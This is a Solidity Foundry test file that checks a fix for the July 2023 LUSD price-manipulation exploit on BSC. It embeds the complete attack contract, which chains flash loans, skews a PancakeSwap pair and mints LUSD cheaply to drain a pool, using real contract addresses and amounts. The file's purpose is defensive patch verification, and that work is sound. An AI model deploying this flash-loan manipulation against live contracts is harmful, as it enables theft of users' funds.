// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the LUSD / LAYER3 (BSC, July 2023) spot-price manipulation.
//
// The fix (patch/fix.diff): Loan.supply() gets its USDT quote through _settledQuote(),
// which reverts when the supply token's PancakeSwap pair wrote its reserves in the
// current block (blockTimestampLast == block.timestamp). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-07-LUSD_exp --match-path test/LUSD_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ILoanP {
    function supply(address supplyToken, uint256 supplyAmount) external;
    function redeem(uint256 orderId) external;
    function getUserOrdersLength(address user) external view returns (uint256);
    function info(address token)
        external
        view
        returns (address payoutToken, uint256 redeemFee, uint256 supplyRatio, uint256 dailyRate);
}

interface ILUSDPoolP {
    function withdraw(uint256 amount) external;
}

interface IDPPOracleP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPancakePairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IPancakeRouterP {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

IERC20P constant USDT = IERC20P(0x55d398326f99059fF775485246999027B3197955);
IERC20P constant BTCB = IERC20P(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c);
IERC20P constant LUSD = IERC20P(0x3cD632C25A4Db4c1A636cFb23B9285Be1097A60d);
ILoanP constant LOAN = ILoanP(0xdeC12a1dCbC1F741cCD02dFd862ab226F6383003);
ILUSDPoolP constant POOL = ILUSDPoolP(0x637De69F45F3b66D5389F305088A38109aA0cf7C);
IPancakeRouterP constant ROUTER = IPancakeRouterP(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPancakePairP constant CAKE_LP = IPancakePairP(0x3F803EC2b816Ea7F06EC76aA2B6f2532F9892d62);

/// The DeFiHackLabs attack from test/LUSD_exp.sol (inline in the test contract there),
/// moved into its own contract so it can run against both versions. Same calls, same amounts.
contract LUSDAttacker {
    IDPPOracleP constant DPPOracle1 = IDPPOracleP(0x26d0c625e5F5D6de034495fbDe1F6e9377185618);
    IDPPOracleP constant DPPOracle2 = IDPPOracleP(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
    IDPPOracleP constant DPPOracle3 = IDPPOracleP(0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A);
    IDPPOracleP constant DPP = IDPPOracleP(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
    IDPPOracleP constant DPPAdvanced = IDPPOracleP(0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d);

    function run() external {
        takeFlashloan(DPPOracle1);
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        if (msg.sender == address(DPPOracle1)) {
            takeFlashloan(DPPOracle2);
        } else if (msg.sender == address(DPPOracle2)) {
            takeFlashloan(DPPOracle3);
        } else if (msg.sender == address(DPPOracle3)) {
            takeFlashloan(DPP);
        } else if (msg.sender == address(DPP)) {
            takeFlashloan(DPPAdvanced);
        } else {
            USDT.approve(address(ROUTER), type(uint256).max);
            CAKE_LP.swap(0, 1_246_953_598_313_175_025, address(this), "0x0");
            BTCB.approve(address(LOAN), type(uint256).max);
            LOAN.supply(address(BTCB), 1_515_366_635_982_742);
            LUSD.approve(address(POOL), type(uint256).max);
            POOL.withdraw(LUSD.balanceOf(address(this)));
            BTCB.transfer(address(CAKE_LP), BTCB.balanceOf(address(this)));
            CAKE_LP.swap(799_764_317_883_596_339_564_612, 0, address(this), "");
        }
        USDT.transfer(msg.sender, quoteAmount);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        USDT.transfer(address(CAKE_LP), 800_000 ether);
    }

    function takeFlashloan(IDPPOracleP oracle) internal {
        oracle.flashLoan(0, USDT.balanceOf(address(oracle)), address(this), new bytes(1));
    }
}

contract LUSDPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xdec12a1dcbc1f741ccd02dfd862ab226f6383003.hex";
    uint256 constant SUPPLY_AMOUNT = 1_515_366_635_982_742; // the attack's 0.001515 BTCB

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_756_866);
        vm.label(address(LOAN), "Loan");
        vm.label(address(POOL), "LUSDPool");
        vm.label(address(CAKE_LP), "CakeLP");
    }

    function _applyPatch() internal {
        vm.etch(address(LOAN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _quote(uint256 amount) internal view returns (uint256) {
        address[] memory path = new address[](2);
        path[0] = address(BTCB);
        path[1] = address(USDT);
        return ROUTER.getAmountsOut(amount, path)[1];
    }

    /// Control: on the original Loan the attack mints LUSD at the skewed price and drains LUSDPool.
    function test_vulnerable_mintAtSkewedPriceDrainsPool() public {
        uint256 poolBefore = USDT.balanceOf(address(POOL));
        LUSDAttacker attacker = new LUSDAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: LUSDPool USDT lost", poolBefore - USDT.balanceOf(address(POOL)), 18);
        assertEq(profit, 9_464_716_730_420_359_231_245, "same profit as the PoC");
        assertGt(poolBefore - USDT.balanceOf(address(POOL)), 9_000 ether, "pool drained");
    }

    /// Patched: the same attack reverts at the quote; no LUSD minted, LUSDPool keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = USDT.balanceOf(address(POOL));
        uint256 lusdSupplyBefore = LUSD.totalSupply();
        LUSDAttacker attacker = new LUSDAttacker();

        vm.expectRevert(bytes("Loan: price moved this block"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: LUSDPool USDT", USDT.balanceOf(address(POOL)), 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "no profit");
        assertEq(USDT.balanceOf(address(POOL)), poolBefore, "LUSDPool keeps its USDT");
        assertEq(LUSD.totalSupply(), lusdSupplyBefore, "no LUSD minted");
        assertEq(LOAN.getUserOrdersLength(address(attacker)), 0, "no order recorded");
    }

    /// Patched: an honest supply prices the BTCB exactly as the router quotes it from settled
    /// reserves (same 50% ratio), and the order can be redeemed.
    function test_patched_honestSupplyAndRedeemWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(BTCB), alice, SUPPLY_AMOUNT);

        (, uint256 redeemFee, uint256 supplyRatio,) = LOAN.info(address(BTCB));
        uint256 expectedMint = (_quote(SUPPLY_AMOUNT) * supplyRatio) / 1e4;

        vm.startPrank(alice);
        BTCB.approve(address(LOAN), type(uint256).max);
        LOAN.supply(address(BTCB), SUPPLY_AMOUNT);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: LUSD minted for 0.001515 BTCB at the settled price", LUSD.balanceOf(alice), 18);
        assertEq(LUSD.balanceOf(alice), expectedMint, "mint = settled quote x supplyRatio");
        assertLt(LUSD.balanceOf(alice), 30 ether, "about $23 of LUSD, not 10,000");
        assertEq(BTCB.balanceOf(address(LOAN)) >= SUPPLY_AMOUNT, true);

        // Redeem in the same block: no interest accrued, LUSD back, BTCB back minus the redeem fee.
        vm.startPrank(alice);
        LUSD.approve(address(LOAN), type(uint256).max);
        LOAN.redeem(0);
        vm.stopPrank();
        assertEq(LUSD.balanceOf(alice), 0, "LUSD returned");
        assertEq(BTCB.balanceOf(alice), SUPPLY_AMOUNT - (SUPPLY_AMOUNT * redeemFee) / 1e4, "BTCB back minus fee");
    }

    /// Patched: right after any swap in the pair the supply waits one block, then works at the
    /// reserves that swap left behind.
    function test_patched_supplyWorksInTheNextBlock() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(address(USDT), bob, 1_000 ether);
        deal(address(BTCB), bob, SUPPLY_AMOUNT);

        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(BTCB);
        vm.startPrank(bob);
        USDT.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokens(1_000 ether, 0, path, bob, block.timestamp);
        BTCB.approve(address(LOAN), type(uint256).max);

        vm.expectRevert(bytes("Loan: price moved this block"));
        LOAN.supply(address(BTCB), SUPPLY_AMOUNT);

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        LOAN.supply(address(BTCB), SUPPLY_AMOUNT);
        vm.stopPrank();
        assertGt(LUSD.balanceOf(bob), 0, "supply succeeds one block later");
        assertEq(LOAN.getUserOrdersLength(bob), 1);
    }
}
